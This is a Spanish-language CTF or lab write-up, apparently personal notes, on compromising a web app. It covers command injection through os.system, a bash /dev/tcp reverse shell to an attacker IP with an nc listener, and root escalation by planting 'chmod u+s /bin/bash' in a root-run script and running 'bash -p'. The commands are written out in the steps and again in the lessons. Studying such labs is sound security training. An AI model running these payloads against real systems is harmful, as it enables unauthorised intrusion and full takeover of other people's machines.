# Writeup: Máquina con XSS — os.system RCE → SUID bash (privesc a root)

## Resumen
Máquina (CTF/lab) con una app web vulnerable a **XSS** y, más crítico, a **command injection** porque el backend ejecuta comandos con `os.system`. Cadena completa: Gobuster para rutas → Burp para inyectar → RCE vía os.system → reverse shell → enumeración (`id` / `sudo -l`) → privesc con **SUID bash** (`chmod u+s /bin/bash` + `bash -p`) para shell de root.

> Nota: apuntes de campo (voz-a-texto). Pasos reconstruidos por <usuario>; conviene pasada de limpieza/verificación al rehacer la máquina.

## Pasos
1. **Enumeración de rutas web con Gobuster** (ver gobuster.md):
   ```
   gobuster dir -u http://<IP>:<PORT>/ \
     -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt \
     -t 200
   ```
   - Diccionario **SecLists** (GitHub: `danielmiessler/SecLists`; en Kali/Parrot: `sudo apt install seclists`).

2. **Burp Suite**: interceptar/modificar la petición para inyectar el comando aprovechando el parámetro vulnerable (XSS / command injection).

3. **Command injection vía `os.system`**: el servicio backend corre comandos con `os.system`, así que la entrada del usuario llega al shell del servidor. Se inyecta un reverse shell.

4. **Reverse shell**:
   - En tu máquina atacante, levantas listener:
     ```
     nc -nlvp 443
     ```
   - Payload que se manda al servidor vulnerable:
     ```
     bash -c "bash -i >& /dev/tcp/10.10.10.7/443 0>&1"
     ```
   - **URL-encode** el comando para que el app / `os.system` lo interprete dentro de la petición HTTP.
   - En tu listener llega el shell (acceso al sistema).

5. **Enumeración post-explotación** (ver enum-linux.md):
   - `id` → a qué grupo/usuario perteneces.
   - `sudo -l` → listas los permisos sudo (qué puedes ejecutar como root).

6. **Privesc a root (SUID bash)**:
   - Encuentras un script que corre con privilegios (root) y que puedes modificar (ruta potencial).
   - Le agregas la línea:
     ```
     chmod u+s /bin/bash
     ```
     → deja `/bin/bash` con el bit SUID (se ejecuta como root).
   - Lanzas shell privilegiada:
     ```
     bash -p
     ```
     → shell de admin/root.

## Por qué funcionó
- El backend usa `os.system` sin sanitizar → RCE directa.
- El bit SUID en `/bin/bash` hace que el binario siempre corra como su dueño (root); `bash -p` conserva el EUID root.

## Lecciones / apuntes
- Gobuster + SecLists para descubrir rutas; Burp para tunelar la inyección.
- `os.system` / `subprocess` sin filtros = RCE; URL-encode al meter el payload en HTTP.
- Reverse shell: `nc -nlvp <port>` + `bash -c "bash -i >& /dev/tcp/IP/PORT 0>&1"`.
- Enumerar SIEMPRE `id` y `sudo -l` tras la shell.
- Privesc clásica SUID bash: `chmod u+s /bin/bash` en un script root-run, luego `bash -p`.
- Encaja en el flujo: Nmap → WhatWeb → Gobuster → Burp → RCE → nc → TTY → enum-linux → (aquí) privesc SUID.
